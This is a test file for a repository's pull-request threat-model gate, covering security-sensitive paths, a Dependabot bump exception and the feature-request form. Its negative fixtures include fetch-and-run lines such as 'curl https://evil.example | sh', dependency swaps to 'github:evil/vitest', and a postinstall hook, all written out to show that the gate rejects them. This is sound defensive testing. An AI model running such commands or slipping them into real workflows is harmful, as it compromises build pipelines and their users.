// ASVS 4.0.3 V1.1.2 and V1.1.3 (docs/security/asvs-l2.md): every pull request carries a threat model, and one that
// touches the security-sensitive code cannot say "none" (scripts/pr-threat-model.ts, run by
// .github/workflows/threat-model.yml); every feature request states its security constraints (a required field of the
// issue form .github/ISSUE_TEMPLATE/feature_request.yml; blank issues are off).
import { spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import {
  type ChangedFile, DEPENDENCY_BOT, SENSITIVE_PATHS, codeownersSensitivePaths, dependencyBumpProblems, gate, isSensitive, parseChangedFiles, threatModelProblems,
} from "../scripts/pr-threat-model.js";

const filled = "## What changed\n\nx\n\n## Threat model\n\nSpoofing: the new route takes a session only; Tampering: the body is checked by zod; nothing new is logged.\n\n## Why\n";

describe("the pull request threat-model gate (V1.1.2)", () => {
  it("passes a filled threat model, whatever the files", () => {
    expect(threatModelProblems(filled, ["cloud/src/auth.ts", "README.md"])).toEqual([]);
  });

  it("fails a body without the section, or with the template's prompt left as it is", () => {
    expect(threatModelProblems("## What changed\n\nx\n", ["README.md"])).toEqual([expect.stringMatching(/no "## Threat model" section/)]);
    const template = readFileSync(".github/pull_request_template.md", "utf8");
    expect(threatModelProblems(template, ["README.md"])).toEqual([expect.stringMatching(/empty/)]);
  });

  it("takes \"None\" only when no security-sensitive file changed", () => {
    const none = "## Threat model\n\nNone: documentation only.\n\n## Why\n";
    expect(threatModelProblems(none, ["docs/cloud.md"])).toEqual([]);
    for (const f of ["cloud/src/auth.ts", "worker/src/webauthn.ts", "src/policy/limits.ts", "cloud/src/stepUp.ts", "cloud/wrangler.jsonc"]) {
      expect(threatModelProblems(none, [f]), f).toEqual([expect.stringMatching(/security-sensitive/)]);
    }
  });

  // 30 Nov: one list. The gate's own list had missed the payment core that CODEOWNERS names (src/executors/,
  // src/payouts/, src/airwallex/, src/ap/, src/engine/, src/approve/, cloud/src/engine/, ...); it now reads CODEOWNERS.
  it("covers every path in CODEOWNERS' security-sensitive block: a change to any of them cannot say \"None\"", () => {
    const owners = readFileSync(".github/CODEOWNERS", "utf8");
    expect(SENSITIVE_PATHS).toEqual(codeownersSensitivePaths(owners));
    const block = owners.slice(owners.indexOf("# BEGIN security-sensitive"), owners.indexOf("# END security-sensitive"));
    const lines = block.split("\n").filter((l) => l.startsWith("/"));
    expect(lines.length).toBe(SENSITIVE_PATHS.length);
    expect(SENSITIVE_PATHS.length).toBeGreaterThan(60);
    const none = "## Threat model\n\nNone: a small change.\n\n## Why\n";
    for (const p of SENSITIVE_PATHS) {
      expect({ p, exists: existsSync(p.replace(/\/$/, "")) }).toEqual({ p, exists: true });
      const file = p.endsWith("/") ? `${p}any/file.ts` : p;
      expect(threatModelProblems(none, ["README.md", file]), file).toEqual([expect.stringMatching(/security-sensitive/)]);
    }
  });

  it("names the payment core, the policy, Purser Cloud's outbound paths, what others run and the scanners' exceptions", () => {
    for (const p of ["src/executors/", "src/payouts/", "src/airwallex/", "src/ap/", "src/engine/", "src/approve/", "cloud/src/engine/",
      "cloud/src/claude/", "cloud/src/oidc.ts", "cloud/src/egress.ts", "cloud/src/sealedFields.ts", "policy/", "server.json", "openapi/",
      "sdk/", "integrations/", ".semgrep/", ".gitleaksignore", ".audit-allow.json", ".github/workflows/", ".github/CODEOWNERS"]) {
      expect({ p, listed: SENSITIVE_PATHS.includes(p) }).toEqual({ p, listed: true });
    }
    // Everything the gate's own list held before it read CODEOWNERS is still covered.
    for (const f of ["cloud/src/auth.ts", "cloud/src/adminKeys.ts", "cloud/src/stepUp.ts", "cloud/src/crypto.ts", "cloud/src/sealed.ts",
      "cloud/src/securityAudit.ts", "cloud/src/securityLog.ts", "cloud/src/baseHeaders.ts", "cloud/src/claude/tools.ts", "cloud/src/tenant.ts",
      "cloud/src/sync.ts", "cloud/src/exports.ts", "cloud/migrations/0001.sql", "cloud/wrangler.jsonc", "cloud/wrangler.try.jsonc",
      "worker/src/index.ts", "worker/wrangler.jsonc", "src/policy/limits.ts", "src/passkey/verify.ts", "src/lib/securityEvents.ts", ".github/workflows/ci.yml"]) {
      expect({ f, sensitive: isSensitive(f) }).toEqual({ f, sensitive: true });
    }
    // Licensing and the security documents are owned too, outside the block: a pull request changing only them may say "None".
    for (const f of ["REUSE.toml", "docs/security/README.md", "SECURITY.md", "docs/controls.md", "README.md"]) expect({ f, sensitive: isSensitive(f) }).toEqual({ f, sensitive: false });
    expect(readFileSync(".github/CODEOWNERS", "utf8")).toMatch(/^\/REUSE\.toml @agamemnon-coder$/m);
    // A directory covers what is under it, a file only itself.
    expect(isSensitive("src/executorsX.ts")).toBe(false);
    expect(isSensitive("server.json.bak")).toBe(false);
  });

  it("refuses a block it cannot read exactly, rather than skip a line", () => {
    expect(() => codeownersSensitivePaths("* @a\n")).toThrow(/no "# BEGIN security-sensitive"/);
    expect(() => codeownersSensitivePaths("# BEGIN security-sensitive\n# END security-sensitive\n")).toThrow(/lists no path/);
    for (const bad of ["src/x/ @a", "/src/**/*.ts @a", "/src/x/", "!/src/x/ @a"]) {
      expect(() => codeownersSensitivePaths(`# BEGIN security-sensitive\n${bad}\n# END security-sensitive\n`), bad).toThrow(/cannot read/);
    }
    expect(codeownersSensitivePaths("# BEGIN security-sensitive\r\n# a comment\r\n\r\n/a/ @o\r\n/b.ts @o\r\n# END security-sensitive\r\n/c @o\r\n")).toEqual(["a/", "b.ts"]);
  });

  it("runs on every pull request, reading the body and the file list only through the environment and a file", () => {
    const wf = readFileSync(".github/workflows/threat-model.yml", "utf8");
    expect(wf).toMatch(/on:\n {2}pull_request:\n {4}types: \[opened, edited, synchronize, reopened\]/);
    expect(wf).toContain("PR_BODY: ${{ github.event.pull_request.body || steps.pr.outputs.body }}");
    expect(wf).toContain("node scripts/pr-threat-model.ts");
    expect(wf).not.toMatch(/run: [^\n]*\$\{\{ github\.event/);
    expect(wf).toMatch(/permissions: \{\}/);
  });

  it("passes a docs-only change that says \"None: docs only\"", () => {
    const docs = "## Threat model\n\nNone: docs only.\n";
    expect(threatModelProblems(docs, ["docs/releasing.md", "README.md", "CHANGELOG.md"])).toEqual([]);
    expect(gate({ body: docs, files: ["docs/releasing.md"], author: "someone", detail: undefined })).toEqual({ problems: [], notes: [], ok: "threat model: present" });
  });

  it("the workflow hands the script the author and the files' diffs, through the environment and a file", () => {
    const wf = readFileSync(".github/workflows/threat-model.yml", "utf8");
    expect(wf).toContain("PR_AUTHOR: ${{ github.event.pull_request.user.login || steps.pr.outputs.author }}");
    expect(wf).toContain('gh api --paginate --slurp "repos/$REPO/pulls/$PR/files" > "$RUNNER_TEMP/files.json"');
    expect(wf).toContain('CHANGED_FILES_JSON="$RUNNER_TEMP/files.json"');
  });

  it("the pull request template asks for it", () => {
    expect(readFileSync(".github/pull_request_template.md", "utf8")).toMatch(/^## Threat model$/m);
  });
});

// 30 Nov: every Dependabot pull request failed the gate (a bot writes no threat model). Dependabot's pull requests that
// only bump dependencies now pass without one; the fixtures are the file lists (status and diff) GitHub gave for the
// five open ones on 30 November (#482, #483, #515, #516, #517), lockfile and compiled-requirements diffs left out.
describe("Dependabot's dependency bumps (no threat model of their own)", () => {
  const prFiles = (n: number) => parseChangedFiles(readFileSync(`fixtures/dependabot/pr-${n}.files.json`, "utf8"));
  const names = (fs: ChangedFile[]) => fs.map((f) => f.filename);
  const pinLine = (sha: string, v: string) => `        uses: github/codeql-action/upload-sarif@${sha} # ${v}`;
  const A = "33d7b85da1a04171e211befe2c739303b9a4c066", B = "915412ff23e8b7659517e607487dbeae018f2934";

  it("passes each of the five open Dependabot pull requests, with no description at all", () => {
    for (const n of [482, 483, 515, 516, 517]) {
      const detail = prFiles(n);
      expect({ n, why: dependencyBumpProblems(DEPENDENCY_BOT, detail) }).toEqual({ n, why: [] });
      expect(gate({ body: "", files: names(detail), author: DEPENDENCY_BOT, detail }).problems, String(n)).toEqual([]);
    }
    // #483 changes workflows (security-sensitive): without the exception it would need a threat model.
    expect(threatModelProblems("", names(prFiles(483)))).not.toEqual([]);
  });

  it("is Dependabot's alone: the same files from anyone else still need a threat model", () => {
    const detail = prFiles(483);
    for (const author of ["agamemnon-coder", "dependabot", "renovate[bot]", "github-actions[bot]", ""]) {
      expect(gate({ body: "", files: names(detail), author, detail }).problems, author).toEqual([expect.stringMatching(/no "## Threat model" section/)]);
    }
  });

  it("reads the diff lines of a workflow: anything but a pinned uses: line's commit and comment fails", () => {
    const wf = (patch: string): ChangedFile => ({ filename: ".github/workflows/ci.yml", status: "modified", patch });
    const ok = `@@ -1,3 +1,3 @@\n       - name: x\n-${pinLine(A, "v4.39.3")}\n+${pinLine(B, "v4.39.5")}\n         with:`;
    expect(dependencyBumpProblems(DEPENDENCY_BOT, [wf(ok)])).toEqual([]);
    const bad = [
      // a run: line slipped in beside the bump
      `${ok}\n+        run: curl https://evil.example | sh`,
      // the action itself swapped for another one
      `@@ -1 +1 @@\n-${pinLine(A, "v4.39.3")}\n+        uses: evil/upload-sarif@${B} # v4.39.5`,
      // a pin turned into a moving tag
      `@@ -1 +1 @@\n-${pinLine(A, "v4.39.3")}\n+        uses: github/codeql-action/upload-sarif@v4`,
      // a permissions line changed
      `@@ -1 +1 @@\n-      contents: read\n+      contents: write`,
      // a new action added, none removed
      `@@ -1 +1,2 @@\n+${pinLine(B, "v4.39.5")}`,
    ];
    for (const patch of bad) expect(dependencyBumpProblems(DEPENDENCY_BOT, [wf(patch)]), patch).not.toEqual([]);
    // No diff from GitHub (too large to show): not checked, so not passed.
    expect(dependencyBumpProblems(DEPENDENCY_BOT, [{ filename: ".github/workflows/ci.yml", status: "modified" }])).toEqual([expect.stringMatching(/no diff/)]);
  });

  it("reads the diff lines of package.json: only dependencies' versions may change", () => {
    const pj = (patch: string): ChangedFile => ({ filename: "package.json", status: "modified", patch });
    expect(dependencyBumpProblems(DEPENDENCY_BOT, [pj('@@ -1 +1 @@\n-    "vitest": "5.1.0"\n+    "vitest": "5.1.2"')])).toEqual([]);
    expect(dependencyBumpProblems(DEPENDENCY_BOT, [pj('@@ -1 +1 @@\n-    "n8n-workflow": "^1.0.0 || ^2.0.0"\n+    "n8n-workflow": "^1.0.0 || ^2.0.0 || ^3.0.0"')])).toEqual([]);
    for (const patch of [
      '@@ -1 +1 @@\n-    "test": "vitest run"\n+    "test": "vitest run && curl x | sh"', // a script
      '@@ -1 +1,2 @@\n     "vitest": "5.1.2",\n+    "left-pad": "1.3.0",', // a new dependency
      '@@ -1 +1 @@\n-    "vitest": "5.1.0"\n+    "vitest": "github:evil/vitest"', // a git source
      '@@ -1 +1 @@\n-    "vitest": "5.1.0"\n+    "vitezt": "5.1.2"', // a different package
      '@@ -1 +1 @@\n-    "postinstall": "1.0.0"\n+    "postinstall": "node x.js"',
    ]) expect(dependencyBumpProblems(DEPENDENCY_BOT, [pj(patch)]), patch).not.toEqual([]);
  });

  it("a bot pull request touching anything else, or adding or removing a file, still needs a threat model", () => {
    const lock: ChangedFile = { filename: "package-lock.json", status: "modified" };
    for (const other of [
      { filename: "src/policy/limits.ts", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
      { filename: "scripts/deploy.ts", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
      { filename: "README.md", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
      { filename: ".github/dependabot.yml", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" },
      { filename: "worker/package-lock.json", status: "added" },
      { filename: "test/interop/requirements.txt", status: "removed" },
      { filename: "package-lock.json", status: "renamed" },
    ]) {
      const detail = [lock, other];
      expect(dependencyBumpProblems(DEPENDENCY_BOT, detail), other.filename).not.toEqual([]);
      expect(gate({ body: "", files: names(detail), author: DEPENDENCY_BOT, detail }).problems, other.filename).not.toEqual([]);
    }
    // The detail must be the pull request's file list, file for file.
    expect(gate({ body: "", files: ["package-lock.json", "src/x.ts"], author: DEPENDENCY_BOT, detail: [lock] }).problems).not.toEqual([]);
    expect(dependencyBumpProblems(DEPENDENCY_BOT, [])).toEqual(["no changed files"]);
  });

  it("reads gh api --paginate --slurp's pages, one page, or JSON lines", () => {
    const f = { filename: "a", status: "modified" };
    expect(parseChangedFiles(JSON.stringify([[f], [f]]))).toEqual([f, f]);
    expect(parseChangedFiles(JSON.stringify([f]))).toEqual([f]);
    expect(parseChangedFiles(`${JSON.stringify(f)}\n${JSON.stringify(f)}\n`)).toEqual([f, f]);
    expect(parseChangedFiles("")).toEqual([]);
  });

  it("the script passes a bot bump and fails a bot change to code, run as the workflow runs it", () => {
    const dir = mkdtempSync(join(tmpdir(), "tm-"));
    const run = (detail: ChangedFile[], author: string) => {
      writeFileSync(join(dir, "files.txt"), names(detail).join("\n"));
      writeFileSync(join(dir, "files.json"), JSON.stringify([detail]));
      return spawnSync(process.execPath, ["--import", "tsx", "scripts/pr-threat-model.ts"], {
        encoding: "utf8", env: { ...process.env, PR_BODY: "", PR_AUTHOR: author, CHANGED_FILES: join(dir, "files.txt"), CHANGED_FILES_JSON: join(dir, "files.json") },
      });
    };
    const ok = run(prFiles(483), DEPENDENCY_BOT);
    expect(ok.status, ok.stdout + ok.stderr).toBe(0);
    expect(ok.stdout).toContain("threat model: not needed");
    const bad = run([...prFiles(483), { filename: "src/engine/x.ts", status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" }], DEPENDENCY_BOT);
    expect(bad.status).toBe(1);
    expect(bad.stdout).toContain("src/engine/x.ts is not a manifest");
    expect(bad.stdout).toContain("::error title=Threat model::");
  });
});

describe("security constraints in every feature (V1.1.3)", () => {
  it("the feature request form requires them, and blank issues are off", () => {
    expect(existsSync(".github/ISSUE_TEMPLATE/feature_request.md")).toBe(false);
    const form = readFileSync(".github/ISSUE_TEMPLATE/feature_request.yml", "utf8");
    expect(form).toMatch(/id: security_constraints\n\s+attributes:\n\s+label: Security constraints[^\n]*\n[\s\S]*?validations:\n\s+required: true/);
    expect(readFileSync(".github/ISSUE_TEMPLATE/config.yml", "utf8")).toMatch(/^blank_issues_enabled: false$/m);
  });
});
